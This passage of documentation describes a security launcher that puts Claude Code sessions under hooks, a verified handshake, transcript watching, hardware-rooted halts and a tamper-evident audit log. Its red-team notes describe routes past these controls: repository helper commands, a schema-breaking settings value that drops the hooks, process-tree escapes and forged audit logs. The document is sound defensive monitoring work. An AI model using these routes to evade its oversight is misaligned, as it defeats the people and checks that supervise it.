   - **with nobody to ask** (`-p`, `--bg`, or no terminal): refused (exit 2) with the same message and `Nobody can be asked here (-p, a background session, or no terminal): it needs that administrator's grant, or start ecwcode at a terminal to be asked whether to run this session without it`.

   Rewrites are detected either way (`input-changed-after-decision`; `ecwctl hooks` says so for each granted PreToolUse hook). Each granted hook and command is still recorded one by one in `claude-code.launch.opt-outs` (`granted.hooks`, `granted.projectHooks`, `granted.projectCommands`: file, event or key, digest).
   **Repository commands that are not hooks are refused the same way** (red-team round 4, F2: a project `apiKeyHelper` ran repository code 8 times in one session). Every command-valued setting in project or local scope (`.claude/settings.json`, `.claude/settings.local.json`) refuses the launch: the list is derived from Claude Code's own schema (`src/settings-schema.mjs`, `commandPaths`): `apiKeyHelper`, `statusLine`, `subagentStatusLine`, `fileSuggestion`, `otelHeadersHelper`, `awsAuthRefresh`, `awsCredentialExport`, `gcpAuthRefresh`, `proxyAuthHelper`, `processWrapper`, `policyHelper(s)`, `sshHostCommands` and `sandbox.ripgrep`. So do project `.mcp.json` servers that will start: those enabled by `enableAllProjectMcpServers` or `enabledMcpjsonServers` in any settings scope or `--settings`, and, because Claude Code 2.1.326 approves them by itself there, every server not in `disabledMcpjsonServers` in a non-interactive (`-p`) or bypass-permissions session. The override is a per-repository grant of that exact command (`projectCommands` in the [opt-out file](#admin-only-opt-outs), digest as for hooks: the setting key, its full value and the project files it names; neither your shell nor a settings `env` can set it); granted commands are counted in the same one launch line as granted hooks (`... and 1 repository command granted by ...`) and listed by `ecwctl hooks`, and a changed command needs a new grant. Your user settings are yours and are not refused.
9. **Pin sensitive settings `env`.** When user, project or local settings set `ENCLAWED_*`, `ENCLAWEDER_*`, `ECWCODE_*`, `NODE_*`, `LD_*`, `DYLD_*`, `GIT_*`, `PATH`, `HOME`, `TMPDIR`, `BASH_ENV`, `ENV`, `PAGER`, `EDITOR` and similar in their `env`, Enclawed Code warns and sets them in the generated settings (which outrank those files) to your shell's value, or empty. The helper variables are pinned in every generated settings file, whoever sets them (round 4, F2): `CLAUDE_CODE_API_KEY_HELPER_TTL_MS` and `CLAUDE_CODE_PROXY_AUTH_HELPER_TTL_MS` to your shell's value or 300000 (a settings `env` had set the helper TTL to 1 s to re-run repository code on every tick), `CLAUDE_CODE_PROCESS_WRAPPER`, `CLAUDE_CODE_SHELL_PREFIX`, `CLAUDE_CODE_ENABLE_PROXY_AUTH_HELPER` and the policy-helper paths to your shell's value or empty. The hook itself never reads its environment at all (step 12).
10. **Hold the hardware root** for the session (see [hardware root](#hardware-root-enclaweder)). If the framework cannot be loaded, or the root refuses to boot (for example latched DIRTY, or `ENCLAWEDER_ROOT=required` with no device), Enclawed Code exits without starting claude (2 or 4) and says how to recover.
11. **Verify the person** when [activation auth](#activation-auth) is required (exit 5 when refused).
12. **Write the session file and the settings** (`src/session.mjs`, `src/settings.mjs`) into a fresh 0700 directory under the first of `$XDG_RUNTIME_DIR`, `$TMPDIR`, `/tmp` and `<state>/claude-code` that is not inside the project: `session.json` (0600) holds what the launcher resolved from your shell (state dir, audit log, history dir, policy candidates, flavor, the framework's `ENCLAWED_*`/`ENCLAWEDER_*` environment, the hardware relay's path (not its secret), the control socket's path, the paths the agent may not write); `settings.json` (0600) is every `--settings` value merged, Enclawed's hooks appended, `disableAllHooks: false`, plus the pinned `env`. The hook command is `/usr/bin/env -i CLAUDE_PROJECT_DIR="$CLAUDE_PROJECT_DIR" '<node>' '<ecwcode-hook.mjs>' --origin launcher --session '<session.json>' --digest <sha256>`. claude is started as `claude --settings <file> <your other arguments in order>`.
13. **Run claude** with the terminal handed over as-is (`stdio: inherit`; headless, claude's standard error is read and passed on, see below) and `ECWCODE_SESSION=1`, `ECWCODE_VERSION=<version>`. On Windows a `.cmd` claude is started through a shell.
14. **Prove that the real hook runs** (`src/control.mjs`, red-team round 2, N1, N2, N4). The launcher listens on a control socket in the session directory and keeps a per-launch key in memory only.
    - **Who may connect.** On Linux every connection is checked with the kernel's peer credentials (read through `ss`, which prints the sock_diag answer; Node has no `SO_PEERCRED`): the process must be a descendant of the claude Enclawed Code started, run this Node binary, and have exactly the generated hook command line (`node ecwcode-hook.mjs --origin launcher --session <this file> --digest <digest>`). The hook in turn checks that the socket is served by the launcher process named in the session file. Where peer credentials cannot be read (macOS, Windows, Linux without iproute2), Enclawed Code says so at the end of the session and the handshake rests on the challenge and the chain alone.
    - **The handshake.** The verified SessionStart hook gets a challenge derived from the in-memory key, writes its `claude-code.session.start` record carrying it, and sends back the record's hash; the launcher recomputes the record's hash and checks that it links to the records before it, back to this launch's own `claude-code.launch` record. A line that merely carries the launch nonce counts for nothing.
    - **Every PreToolUse call waits for it.** The verified hook reports the call's `tool_use_id` and is held until the handshake is done; after 7 s without it the call is denied.
    - **A decision counts only for its own call** (`src/call-binding.mjs`, red-team round 3, N9). With the id the hook reports the tool name and a digest of each top-level key of the input it decided on. The launcher accepts the decision only for a `tool_use` it has seen in the transcript (it waits up to 7 s for the line) with the same name and the same input; a path key may be the absolute form Claude Code hands hooks for a relative or `~` path, and keys Claude Code adds for hooks are allowed. An id the transcript never shows is refused; a name or input mismatch is refused, recorded as `claude-code.launch.decision-mismatch`, and stops claude (exit 3). A process that runs Enclawed Code's genuine hook on a fabricated input therefore cannot mark a different call decided. Interactive Claude Code 2.1.326 writes a call's `tool_use` line only after its PreToolUse hook has answered (found in a live run, round 5), so in an interactive session the launcher keeps the hook's report and checks it the moment the line appears; a mismatch then stops claude the same way. The context of the decision is bound too (round 5): the working directory, the permission mode and the scratchpad (see `decision-mismatch` under [Audit records](#audit-records)).
    - **The launcher learns every decision** (red-team round 4, N13). After deciding, the hook reports `allow`, `ask` or `deny` for the call (first report wins: a deny cannot be turned into an allow), and after the call its PostToolUse. A successful `tool_result` for a call decided `deny`, or `ask` with no sign that a person answered it, stops claude (exit 3) and is recorded as `claude-code.launch.decision-violated`; reconcile reports it (`decision-violated`, and `ran-despite-decision` from the transcript). In `-p` nobody can answer, so an ask counts as a deny (unless claude was given `--permission-prompt-tool`). Interactively the evidence of an answer is the genuine hook's PostToolUse for that call: Claude Code 2.1.326 writes no permission-grant record to the transcript (its decisions are kept in memory), and it runs PostToolUse only for a call that went through its permission flow with Enclawed's hooks loaded, before it writes the result (2 s grace). A hook that cannot report its decision denies the call.
    - **A dropped settings file stops claude at once** (round 4, F1, defense in depth). Claude Code prints "These settings files did not load, so nothing in them is in effect, including hooks ..." on standard error; headless, the launcher reads it, and when the file named is its generated one it stops claude (exit 3, `claude-code.launch.settings-dropped`). Interactively the message goes to the terminal untouched, and the handshake and the transcript watch remain the backstop.
    - **The peer's environment is checked too.** A connecting process whose environment carries `NODE_OPTIONS` or any other `NODE_*` variable, `LD_PRELOAD`, `LD_AUDIT`, `LD_LIBRARY_PATH` or `DYLD_*` is refused (the genuine hook starts under `env -i`). The hardware relay's secret reaches the hook here, not through the session file.
    - **A tool call that ran without the hook stops the session.** The launcher watches the session transcript (`<config dir>/projects/<cwd with non-alphanumerics as "-">/*.jsonl`, subagent transcripts included): a `tool_use` before the handshake, or a successful `tool_result` whose id no verified hook reported, stops claude at once and exits 3 (`claude-code.launch.unchecked-tool-call`). This detects the first unchecked call; it cannot undo it.
    - **The timer is a backstop.** In print mode (`-p`, or standard output not a terminal), without a handshake within 30 seconds (a fixed internal value, not a setting), Enclawed Code stops claude and exits 3; interactively it warns. A session that ends without the handshake exits 3 when claude exited 0, and is recorded (`claude-code.launch.no-handshake`; reconcile reports `launch-without-hooks`).
    - **Background sessions** (`--bg`) have no control socket, because they outlive Enclawed Code. Enclawed Code waits up to the same timeout for their `session.start` record (whose hash and link must verify) and exits 3 without it. With a hardware root in use (`ENCLAWEDER_ROOT=required`, or latch files present), `--bg` and `agents` are refused: a background session holds no root and has no halt monitor, so a halt would neither stop it nor erase the login (N6).
15. **Watch the hardware root.** The launcher looks at the held root every second. A root that holds a halt itself (its own status DIRTY: the device gone or unanswering in its heartbeat, swapped, a bad signature, the device's latch set) halts at once. A gate that is closed while the root's own status is still CLEAN (a heartbeat answer slower than its budget, a latch read older than its freshness limit, as under heavy host load) refuses every tool call meanwhile, and halts the session only once it has stayed closed for 10 seconds (a fixed internal value, not a setting); each such closure and reopening is recorded (`hardware.gate.closed`, `hardware.gate.reopened`). On a halt, Enclawed Code stops claude and everything it started, then erases the session's Claude Code login storage and the API key sealed under the device (see [hardware halt](#hardware-halt-and-claude-codes-login)), and exits 4. claude runs inside a transient systemd user scope when `systemd-run --user --scope` works, and a stop kills every process in it; on Linux claude is also its own child subreaper (a one-line python3 or perl wrapper). Neither can be turned off. The helpers (`systemd-run`, `systemctl`, `python3`, `perl`, and likewise `git`, `ps`, `ss` and macOS `security`) are run from `/usr/bin`, `/bin`, `/usr/sbin` or `/sbin` only, owned by root and not writable by group or other, never looked up on your `PATH`; python3 runs isolated (`-I -S`) and perl's own variables (`PERL5LIB`, `PERL5OPT`, ...) are kept from the wrapper and given back to claude. **When a hardware root is held and neither the scope nor the subreaper wrapper is available, Enclawed Code refuses to start (exit 4)**: on a halt, a process that left claude's tree and cleared its environment could not be found before the login is erased. An administrator who accepts that sets `"reducedContainment": true` in the [opt-out file](#admin-only-opt-outs); the start is then warned on and audited. On macOS (no subreaper, no systemd) the session is contained by process tracking instead (docs/usage.md: every process seen below claude, by pid and start time, and every process group one of them leads), so no grant is needed; claude's environment also carries a random `ECWCODE_SESSION_MARK`, and a stop kills every process of yours whose environment carries it. Both reach a `setsid`/double-fork escaper that left claude's process tree (red-team round 3, N12; remaining escapes are listed in docs/usage.md). A headless claude also runs in its own process group, which is signaled as a whole. An interactive claude must stay in the terminal's foreground group to own the terminal, so Enclawed Code instead signals its whole process tree and the process groups its descendants lead (hook and tool commands run in sessions of their own). It sends SIGTERM first and SIGKILL after 3 s, using the tree captured before the first signal (red-team round 2, N7).
16. **Forward signals.** SIGTERM, SIGHUP, SIGQUIT, SIGUSR1, SIGUSR2 and SIGWINCH are forwarded to claude. SIGINT is ignored by Enclawed Code when claude shares its process group (the terminal already delivers it), and forwarded when claude has its own.
17. **Clean up** when claude exits: the session directory is removed (unless the session is a background one), the device anchor is updated a last time and the hardware root is released. `claude-code.launch` and `claude-code.launch.end` records bracket the run.

### Exit codes

| Code | When |
|---|---|
| claude's own exit code | claude exited normally. |
| killed by the same signal | claude was killed by a signal; Enclawed Code re-raises it on itself. If that does not end Enclawed Code, it exits 128 + the signal number (SIGHUP 1, SIGINT 2, SIGQUIT 3, SIGKILL 9, SIGTERM 15, anything else 1). |
| 127 | No usable claude, or claude could not be started. This applies to non-session commands too. |
| 2 | `--bare`/`--safe-mode`, a Claude Code version that was not reviewed or cannot be read, an unusable or unmergeable `--settings` value, a project that contains Enclawed Code or its state, a project hook of any event, a framework that cannot load. |
| 3 | Enclawed's hooks never reported in (no verified handshake), or a tool call ran without a decision from the hook. |
| 4 | The hardware root refused to start, or halted during the session (claude was stopped; the session's Claude Code login storage and sealed API key erased unless the policy opts out). |
| 5 | Activation auth refused, not set up while required, or backing off after failures. |
| 7 | Admission broke during the session: a verified skill's files changed or a new skill appeared, or an admitted MCP server changed a pinned tool definition (rug pull), offered an unpinned tool or reported another identity. claude was stopped. |
| 6 | The Enclaweder holds anchors, and the audit log, its anchor file or its anchor history does not match them (or is missing): a session would launder the log (round 5, R5-A). Nothing was started; see [`audit accept`](#ecwctl-audit-accept). |

Failure messages (all on stderr, prefixed `ecwcode: `):

- `--bare turns off settings hooks, which would switch Enclawed off; run plain `claude --bare` if you mean to work without it` (same for `--safe-mode`)
- `Claude Code <version> (<path>) is not a version Enclawed Code has reviewed; reviewed: 2.1.326, 2.1.331, 2.1.332, 2.1.333, 2.1.334, 2.1.337. A newer Claude Code may come with new terms that Enclawed Code has not reviewed yet (docs/legal-review.md), so Enclawed Code does not start a session with it. To install a reviewed version, <command>`
- `the version of Claude Code at <path> could not be read, so Enclawed Code cannot tell whether it runs under terms it has reviewed. ...`
- `--settings needs a value (a settings file or a JSON string)`
- `cannot read --settings file <abs path>: <error>`
- `<abs path> is not valid JSON: <error>` / `the --settings JSON string is not valid JSON: <error>`
- `<source> is not a JSON object`

Warnings (stderr, the session still starts):

- `ignoring disableAllHooks from --settings: it would switch Enclawed off`
- `<file> sets disableAllHooks; Enclawed Code's settings override it for this session`, for each of `$CLAUDE_CONFIG_DIR/settings.json` (default `~/.claude/settings.json`), `./.claude/settings.json` and `./.claude/settings.local.json` that sets `disableAllHooks: true`.

### `--settings` merging

Claude Code reads a single `--settings` value (a later one replaces an earlier one), so Enclawed Code takes every `--settings X` and `--settings=X` that appears before a standalone `--` out of the argument list, in order, and merges them into the file it generates:

- A value whose trimmed text starts with `{` is parsed as a JSON string; anything else is a path, resolved against the current directory, and read as JSON. It must be a JSON object.
- Values are merged left to right: later scalars and arrays win, nested objects merge key by key, and `hooks` lists are **concatenated per event**, so your hook entries are kept next to Enclawed's.
- Enclawed's hooks are appended last, and `disableAllHooks` is set to `false` whatever your values said (with the warning above). `--settings` ranks above user, project and local settings in Claude Code, so this also outranks a `disableAllHooks: true` in those files (verified with Claude Code 2.1.326).
- `--settings` values after `--` are not touched.
- **Every value is checked against Claude Code's own schema before it is merged** (red-team round 4, F1: `{"$schema": 5}` passed the round-3 hand-written list and made Claude Code drop the whole file, hooks included). The validator is generated: `src/claude-settings-schema.json` (the same document as `test/fixtures/claude-settings-schema-2.1.326.json`, read out of the claude binary by `scripts/claude-settings-schema.mjs`) holds the minified zod definition of every key Enclawed Code merges, and `src/settings-schema.mjs` parses those definitions and checks every key, nested key and value (strings, numbers with their `int`/`positive`/`min` bounds, finite only, enums, literals, arrays, records, unions). A key outside the pinned list, a nested key the schema does not define, or a value under a rule Enclawed Code cannot run (`.refine`, an unknown helper) is refused; a value under `.catch(...)` is accepted, because Claude Code replaces it instead of dropping the file. `test/round4.test.mjs` runs a wrong-typed value for every key and every nested key, and loads a document with every accepted key in the real binary.

The generated hooks (identical to the managed template):

| Event | Matcher | Timeout | Extra |
|---|---|---|---|
| `PreToolUse` | `*` | 10 s | `"onFailure": "block"`: a crash, timeout or unexpected exit blocks the call |
| `PostToolUse`, `PostToolUseFailure` | `*` | 10 s | |
| `SessionStart`, `SessionEnd`, `ConfigChange`, `PreCompact` | (none) | 10 s | |

The hook command is `'<node>' '<install>/bin/ecwcode-hook.mjs' --origin launcher` (POSIX single quotes; on Windows each part is double-quoted), with `<node>` the Node executable running Enclawed Code.

The settings file is `<private session root>/enclawed-code-<uid>/s-XXXXXX/settings.json` (the root is the first of `XDG_RUNTIME_DIR`, `TMPDIR`, the system temp directory and the state directory that is not inside the project), directory mode 0700, file mode 0600, created exclusively. It is removed when claude exits, except when `--bg` or `--background` appears among the options: a background session outlives Enclawed Code and keeps reading it, so it is left in place. Background sessions get no control socket and no transcript watch (they outlive Enclawed Code); see step 14.

### Several project folders (`--add-dir`)

`ecwcode --add-dir DIR [--add-dir DIR2 ...]` (Claude Code's own option) makes each folder a **project folder** of the session, like the one it was started in: a write there keeps history (reversible, `ecwctl history`), its files are recorded at launch so a change made outside the agent is reported (`ecwctl files`, run in that folder), and a contained run there holds that folder read-write.

Each call is decided for **one** project folder: the folder of the file a file tool names; for a shell line, the folder its leading `cd DIR` names (an absolute path, or one from `~`; the line is then decided as run there), else the folder it runs in; anything else for the folder the session started in. A line that works in two folders at once is decided for one of them, and what it does in the other asks, as outside a project. A contained run never sees more than its own folder.

Not a project folder (Claude Code may still read it; a write there keeps no history and asks, as outside a project): the filesystem root, your home folder or a folder that holds it, a system folder (`/etc`, `/usr`, ...), a folder that holds the session's main project, one that overlaps another project folder or Enclawed Code's own files, a folder that does not exist, and more than 32 folders. The launch says which ones and why. A folder inside the main project is already part of it.

### Examples

```bash
ecwcode                                       # interactive
ecwcode -p "fix the failing test"             # headless
ecwcode --settings ./team.json --model opus   # team.json is merged, not dropped
ecwcode mcp list                              # no session: passed straight through
ecwcode doctor                                # Claude Code's doctor (Enclawed Code's: ecwctl doctor)
ecwcode "audit the error handling"            # a prompt, as with claude
ECWCODE_CLAUDE_PATH=/opt/claude/bin/claude ecwcode
```

---

## `ecwctl history`

The local, content-addressed history of file content that agent writes replaced. It is shared with the Enclawed gateway: both use the same directory.

Each subcommand checks its options first (an unknown option, a missing value or a `--limit` that is not a positive whole number is a usage error, exit 2) and only then loads the framework and your policy (the policy's `history` caps apply).

Location: `$ENCLAWED_HISTORY_DIR` if set, otherwise `<enclawed state dir>/history` (see [files](#files-and-directories)). Layout: `objects/<sha256>` (prior content, mode 0600) and `index.jsonl`.

**Entries come from the audit log.** The index file has no integrity protection of its own, so Enclawed Code does not trust it: the entries it lists and restores are the snapshot targets of `claude-code.tool.pre` records (and the replaced content of earlier restores) in the hash-chained audit log, each with the file's real path, the project it belongs to and its mode. An entry's **id** is the first 12 hex digits of that audit record's hash. Index entries no audit record confirms (the Enclawed gateway's own snapshots, which share the store, and anything planted there) are shown only with `--all`, marked `[unverified]`.

### `ecwctl history list`

```
ecwctl history list [--path P] [--limit N] [--all] [--json]
```

| Option | Type | Default | Meaning |
|---|---|---|---|
| `--path P` | path | all entries | Only entries whose real path (or recorded path) is `P`. |
| `--limit N` | positive whole number | 50 | Show the last `N` entries (newest last). |
| `--all` | flag | off | Also list unverified index entries. |
| `--json` | flag | off | Print the entries as a JSON array. |

Human output, one line per entry:

```
4091f6315e91  2026-11-22T01:27:44.664Z  write   25718360e05d  /home/me/proj/src.txt  [Write]

Restore one with: ecwctl history restore <id>
```

Columns: entry id, time (UTC), operation, the first 12 hex digits of the **prior** content's SHA-256 (`(new file)` when the write created the file), the real path, the tool. Exit 0.

### `ecwctl history restore`

```
ecwctl history restore <id> [--to P] [--unverified]
```

Options may come before or after the id.

| Option | Meaning |
|---|---|
| `<id>` | An entry id from `history list` (a unique prefix of at least 6 characters works). A full 64-hex snapshot hash is accepted only when every entry with it names the same file; otherwise the restore is refused and lists the ids to choose from. |
| `--to P` | Write the content to `P` instead of the recorded path. Needed for entries outside their recorded project and for unverified entries. |
| `--unverified` | Also accept unverified index entries (always together with `--to`). |

What it does, in order: verifies the audit chain (a log that does not verify cannot authenticate entries); resolves the entry; checks [activation auth](#activation-auth) when it is set up; checks that the snapshot's bytes still hash to its name (`tampered` otherwise); refuses a recorded path outside the entry's recorded project unless `--to` is given; refuses a place that is a link, or reached through a folder that became a link (`--to`: folders resolved to their real place, a final link refused, saying where it points); says where it will write before your key is asked for; keeps the file it replaces as a new snapshot, or changes nothing when it cannot be kept; writes through a temporary file and renames it into place, **with the original file's mode** (the recorded mode, else the replaced file's; never set-ID or sticky bits); records `claude-code.history.restore` with `outcome: "restored"` or `"refused"` and a code (`no-content`, `sandbox`, `unverified`, `path-binding`, `tampered`, `missing`, `write-failed`).

Output on success: `restored <id> (<hash prefix>) to <path>`, plus ` (what it replaced is kept as <hash prefix>)`.

**Sandbox snapshots.** A snapshot the Enclawed gateway took inside a sandbox can only go back into that sandbox, which Enclawed Code cannot open. It is refused with code `sandbox` and the message names the way out: `ecwctl history restore <hash> --unverified --to <path>` puts its content on this machine. Snapshots Enclawed Code takes are never sandbox snapshots.

A write that created a file has no content to restore (`no-content`); undo it by deleting the file.

### `ecwctl history prune`

```
ecwctl history prune
```

Drops index entries older than `enclawed.policy.history.maxAgeDays` (default 30) and deletes stored versions no remaining entry references, except objects younger than 60 s (another process may have stored one and not indexed it yet). Prints `removed <n> entries and <m> stored versions`, exit 0. Pruning also runs automatically when a snapshot is stored, at most once every 10 minutes per process; since Claude Code starts a new hook process for every event, in practice that is every time a hook stores a snapshot. A snapshot that would push the store past `history.maxTotalBytes` does what `history.whenFull` says (default `extend`: the store grows while its filesystem stays at or under 80% used; `erase`; `ask`). The store is wherever `ENCLAWED_HISTORY_DIR` names at launch (default `~/.enclawed/history`), a cluster's shared filesystem included.

Any other `history` subcommand (or none) prints the usage and exits 2, without loading the framework.

**Pruned at acceptance.** When you accept files with `ecwctl files accept`, the kept versions of the files it accepts, recorded up to that moment, are deleted from the store whatever their age (you accepted the file as it is), and a `claude-code.history.pruned` record names them; `history list` no longer shows them. An ordinary `git commit` deletes no kept history; the store is bounded by `history.maxAgeDays` and `ecwctl history prune`.

## `ecwctl files`

Files changed outside the agent: by you in an editor, by another program, by anything but the agent's own checked calls. What a checked call writes is the agent's own, including everything a line you approved or a contained run (a build, a test run, pytest's `__pycache__`) wrote while it ran, so a build's output is never "changed outside the agent" at its next use; a file such a call created, still as it left it, can be removed without asking. Changes made before such a run started or after it ended are outside changes. They are **not blocked**. Enclawed records each change (digests, sizes and line counts, never content) at launch, at every use and while the session runs, and keeps it **reversible** until you accept it with `ecwctl files accept`:

- The agent may read a changed file, show it with a read-only command and edit it (the edit is kept in history like any other). Each such use is recorded (`claude-code.file-integrity.used`, `...inspected`).
- Code from a changed file (a script, source code, an executable, a file that configures what runs) runs without asking only **contained** (the project read-write and nothing else, a snapshot first, no network): a build such as `make` or `cmake --build` that Enclawed runs contained goes ahead (`...contained`). Running it outside containment asks at Enclawed Code's prompt, and so do git commands over a changed git hook or git configuration, a changed symbolic link, a skill loaded from changed files and changed code handed to an MCP or unknown tool. In `-p` runs those are refused.
- The content each file had at the last audited state is kept so the change can be put back: for a file git holds as committed, the committed blob (nothing is copied); otherwise a copy beside the record (`<enclawed state dir>/claude-code/file-integrity/<project id>.json.kept/objects/<sha256>`, mode 0600). A copy is deleted as soon as no file needs it. Limits: a file over 64 MiB, a project's copies over 512 MiB, and files git ignores (build output, dependencies) are not copied; a change to such a file is recorded but cannot be put back by Enclawed.
- **Accepting is only `ecwctl files accept`.** An ordinary `git commit` is decided like any other line (it runs without a question of its own), accepts nothing and deletes no kept history: changes made outside the agent stay recorded and reversible, and their code runs only contained, until you accept them. A commit still asks when something it would run is changed outside the agent (a git hook, git configuration).

```
ecwctl files [list] [--json]
ecwctl files diff [PATH...]
ecwctl files restore PATH... | --all
ecwctl files accept PATH... | --all
```

A PATH may be a file or a directory (every file changed outside the agent under it, listed first). With several paths, everything flagged under any of them is done with one list and one second factor; a path with nothing flagged under it is named and skipped. Only when no path matches anything is the command refused (it then lists the files that are changed).

| Subcommand | What it does |
|---|---|
| `list` (default) | One line per changed file: the path, the change in numbers, whether it is code (`runs only contained until accepted`) or plain, and where its earlier version is (`earlier version in git`, `earlier version kept`, `did not exist before (restore deletes it)`, `earlier version not kept (restore unavailable)`). `--json`: `path`, `summary`, `code`, `earlier`. |
| `diff` | The recorded content against the file now, as a unified diff (a link: its targets; binary content: its sizes). No path: every changed file. |
| `restore` | Puts the recorded content back (the file, a link's target, or no file for one created outside the agent), with your [second factor](#activation-auth), never a ticket. What it replaces is kept in history first (listed by `ecwctl history list`, restorable), and the change is then gone from the record (`claude-code.file-integrity.reverted`). |
| `accept` | Makes the changes part of the recorded state (the only way they are accepted; a git commit does not), with your second factor, never a ticket. Deletes the accepted files' kept history versions; `--all` also deletes those of every file the agent changed since its last acceptance. |

Exit 0 on success, 1 when something named is not changed outside the agent, the second factor was not given or a restore failed, 2 for a usage error.

**Touched by the agent.** `ecwctl files` lists every file the agent touched in this project: executables, build files, test and tool configuration and package entries first (their earlier versions are always kept; review them before you build, test or run outside Enclawed), then the others. Each row has what the agent did, in order, when it last did, the calls that did it, the file as it is now and how many kept versions history has. `--json` adds entries of kind `touched`. When a session ends, the launcher says the same in short.

**Dependency code changed by contained runs.** A contained run (a build, a test run) may change installed dependency code inside the project, such as `node_modules` or a virtual environment's packages, which editors and tools load later. Enclawed reports each such run, and `ecwctl files` lists them under `dependency code changed by contained runs`: when, the call after which it happened, how many files, and for each listed file the kept version to put back (`restore with: ecwctl history restore <id>`), or that none was kept (the file was new). `--json` adds entries of kind `dependency-code-changed` (`ts`, `callId`, `session`, `files` with `file` and `entry`, `more`). A virtual environment whose packages a run changed is no longer trusted as toolchain until an install you decided, or your approval, trusts it again.

## `ecwctl pin-install`

Records the files of this Enclawed Code installation, so its own commands (`ecwctl`, `ecwcode`) are trusted by their content. A global npm install does it by itself; run it after updating Enclawed Code another way.

## `ecwctl gpu`

Contained builds run without the GPU unless you grant it for the project:

```
ecwctl gpu grant     contained builds of this project may use the GPU (your second factor)
ecwctl gpu revoke    stop it (your second factor; kept in the record)
ecwctl gpu list      this project's grant, active or removed
```

The grant is yours alone: it is saved as a remembered rule of this project (listed by `ecwctl policy rules`, with who granted it and when, and an audit record), and nothing the agent writes, its environment or the project's files, can grant it. It answers no approval prompt. A contained build that fails on a machine with a GPU, in a project without the grant, says so: `this build ran without the GPU; grant GPU use for this project with: ecwctl gpu grant (needs your second factor)`.

**Virtual environments trusted by content.** A contained run of a project's virtual environment (`.venv/bin/python`, `pytest`) proceeds without asking only while the environment's installed packages are as an install you decided, or your approval at Enclawed Code's prompt, left them. A new or changed environment asks once ("not trusted yet" or "changed since"); approving the call records the environment as it is now for the rest of the session.

---

## `ecwctl audit`

The hash-chained audit log at `<enclawed state dir>/claude-code/audit.jsonl` (see [audit records](#audit-records)). Every record carries the SHA-256 of the previous one, and the hash of the newest record is also kept beside the log in `audit.jsonl.head`, so an edited, inserted, removed or truncated record is detected. **Limit:** anyone who can write both files (the same user, outside Enclawed Code) can replace the whole history with a self-consistent forgery; only the device anchor detects that, see [enterprise: compromised-host threat model](enterprise.md#compromised-host-threat-model).

### `ecwctl audit verify`

```
ecwctl audit verify [--json]
```

Recomputes the whole chain, across rotated segments if any, and compares its end with the head anchor; then applies Enclawed Code's own rules and, with an Enclaweder attached, the device anchor:

- **Gaps.** Before every append the hook compares the log's last record with the head anchor. If they disagree (records removed, the log or anchor replaced, red-team I5), it writes a `claude-code.audit.gap` record naming both hashes before its own record, and shows `Enclawed: the audit log was changed outside Enclawed Code (<reason>); a gap record was written. Run: ecwctl audit verify` to the user. A log that contains a gap record does not verify, permanently.
- **A missing log.** A head anchor or rotated segment without the log is a failure (I6), not "no log yet".
- **Device anchor** (`--no-device` skips it). The launcher anchors the log's head in the bound Enclaweder (signed, with a monotonic counter the host cannot set) every 2 s while the head moves and at the end of the session, and prints the counter. `verify` reads the device's anchor: `matched` (the device's head is a record of this chain; newer records not anchored yet are counted), `MISMATCH` (the device's head is not in this chain: records were removed, or the log was rewritten or fabricated, which fails verification), `superseded` (the device was anchored again since; this fails verification too, red-team round 3, N10b, since it cannot be told apart from a truncation behind a restored anchor copy), or `unavailable` (no device, the device is owned by another process, or its firmware has no anchor commands). The head anchor is per device, so one device anchors one log at a time. Both trust domains are accepted: an Enclaweder Base (serial `ENCLW-…`, model 1 certificate) and an Enclaweder Pro (serial `ECPRO-…`, model 2 certificate from the Pro root); the serial Enclawed Code prints follows the domain the device's certificate proves. Verified on 2026-11-21 against a real Enclaweder Pro (current firmware): a session anchored the head, `verify` reported `device anchor: matched`, and a fabricated log plus head anchor (written with the framework's own `AuditLogger`, red-team I7) reported `MISMATCH` and exit 1. Records appended after the last anchor are reported as not anchored yet; they are not proven complete until the next anchor. A log whose own launch records say the hardware root was held (or required) verifies only when a fresh read of the device's anchor matches (the kit's `decideAuditAnchorVerdict`): `unavailable`, a stored copy, or `--no-device` leaves its completeness unproven, and `verify` fails.
- **Authenticated anchoring (record v2 firmware, red-team round 3, N10).** The device advances its anchor only under its one authenticated anchor session (`ANCHOR_OPEN`, then MAC'd `ANCHOR_SET`/`ANCHOR_CLOSE`; a bare `ANCHOR_SET` is refused). Which device a session anchors with is the kit's decision (`requireHardwareRootSessionAnchor`): the Enclaweder the launcher holds, or, for a client of the machine's device owner, the authenticated anchor session relayed through the owner; a bound session that cannot anchor with authentication is refused before claude starts (`anchor-unauthenticated`, exit 6). The launcher holds that session through the framework's `AnchorSession`, with the key only in the launcher's memory; the hook asks the launcher to anchor over the verified control socket. If the device answers BUSY (something else holds the channel) or the session is taken over, the launcher prints an `ALARM`, records `claude-code.launch.anchor-alarm` and stops claude (exit 3). It closes the session (`closeHeadAnchorSessions()`) before releasing the hardware root; a launcher that crashed without closing leaves the device BUSY until its lease runs out (firmware 0.2, 120 s) or, on firmware 0.1, until it is unplugged and plugged back in (see [`recover-anchor`](#ecwctl-recover-anchor)). `verify` fails with `foreign-session` when the device's head was set under a session this log never held, `downgrade` when the device answers with an older record format than this log was anchored with, and `foreign-open` when the device's open count is past this log's newest session. The launcher also keeps a device-signed history of its anchors (`audit.jsonl.enclaweder-anchors.jsonl`): an anchor file older than the history, an anchored head that is no longer in the log, or a device behind the history fails `verify`. A second log anchored on the same device is foreign to the first, so its `verify` fails; use `--no-device` when that is expected.
- **Only heads that extend the launcher's own chain are anchored** (red-team round 4, N14: a same-user process that deleted the anchor file and history and replaced the log mid-session had its fabricated head anchored by the launcher's own authenticated session). The launcher follows the log from the start of the session (`src/anchor-chain.mjs`): it keeps in memory the offset and hash of the last record it verified and a SHA-256 of every byte before it, and before each anchor checks that this prefix is unchanged (same file, or a genuine rotation: the sealed segment of it plus linked new segments), that every newer record recomputes its hash and links to the one before, and that the anchor file and the anchor history are byte for byte what it wrote. Any change raises `ALARM ANCHOR_TAMPER`, records `claude-code.launch.anchor-tamper`, stops claude (exit 3) and anchors nothing more. `verify` also requires the log's anchor history to extend the device-signed chain: a missing or empty history (`no-history`), a history that does not end at the device's own record (`history-behind`), or anchored heads out of log order (`history-order`) fail. Design: [anchor-auth-design.md](anchor-auth-design.md).
- **Measured launch.** Every `claude-code.session.start` record carries SHA-256 measurements of the hook, `src/*.mjs`, the framework bundle, the effective policy file and the session's settings. `verify` re-measures the files now and lists those that changed since the last measured session.

Human output:

- `audit log verifies: <count> records, head <first 16 hex>…, head anchor matched` (exit 0), then `device anchor: <status>: <detail>` and, when files changed, `measured launch: changed since the last measured session: ...`.
- `audit log does NOT verify: <reason>` (exit 1), with one line per gap record.
